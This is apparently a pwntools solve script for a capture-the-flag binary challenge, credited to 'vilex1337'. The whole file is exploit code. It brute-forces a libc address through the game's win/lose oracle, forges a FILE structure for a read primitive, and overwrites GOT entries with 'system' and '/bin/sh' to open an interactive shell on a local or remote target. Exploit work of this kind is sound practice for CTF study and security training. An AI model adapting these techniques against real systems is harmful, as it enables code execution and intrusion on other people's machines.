from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = ELF(_path)
libc = ELF("./libc-2.39.so", checksec=False)
_arch = 64
context.arch = 'amd64'

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

def _log(_str, _data):
    print(f"{_str}: {hex(_data)}")

chall = conn()

def _op(_rgx, _data):
    chall.sendafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _guess(_num):
    _op(b'> ', b's\n')
    payload = b'+\n' + str(_num).encode() + b'\n'
    _op(b'number: ', payload)
    chall.recvuntil(b'Simulation result: ')
    result = chall.recv(3).decode()
    if(result == 'Bot'):
        return True
    else:
        return False

def _bits(_1, _len):
    return ((1 << _1) - 1) << (_len - _1)

def _find_numbit():
    _l = 0
    _r = 64
    _m = int((_l + _r) / 2)
    while(_l != _m) and (_r != _m):
        if(_guess(_bits(_m, 64)) == False):
            _r = _m
        else:
            _l = _m
        _m = int((_l + _r) / 2)
    if(_guess(_bits(_l, 64))):
        return _l
    return _r

def _brute(_num):
    _post = 0
    _ans = 0
    _unused = _num
    while(_post < 48):
        #case 0
        _mask = _bits(_unused, _unused + 1)
        _mask <<= _post
        _mask += _ans
        if(_guess(_mask) == True):
            _ans += (1 << _post)
            _unused -= 1
        _post += 1
    return _ans

def _fight(mode):
    _play = 0
    if(mode == '1'):
        _play = (1 << 64) - 1
    _op(b'> ', b'f\n')
    _op(b'Player plays: ', str(_play).encode() + b'\n')

def _craft_payload(_data):
    _bin = bin(int.from_bytes(_data, 'little'))[2:][::-1]
    for i in _bin:
        _fight(i)

def _reseed():
    _op(b'> ', b'r\n')

def main():
    _num = _find_numbit()
    libc.address = _brute(_num) - 0x955c2
    _log("Libc", libc.address)
    fp = FileStructure()
    fp.read(0x404018, 0x78)
    fp.fileno = 0
    fp._lock = 0x404500
    fp.vtable = libc.sym['_IO_file_jumps']
    payload = p(0) + b'/bin/sh\x00' + p(0x4040a0) + bytes(fp)
    _craft_payload(payload)
    _reseed()
    payload = p(0x404028) + p(libc.sym['system']) + b'/bin/sh\x00' * 5 + p(0) * 2
    payload += p(libc.address + 0x2045c0) + p(0) + p(libc.address + 0x2038e0)
    payload += p(0) * 3
    _op(b'Bot reseeded!', payload)
    check()

if __name__ == "__main__":
    main()
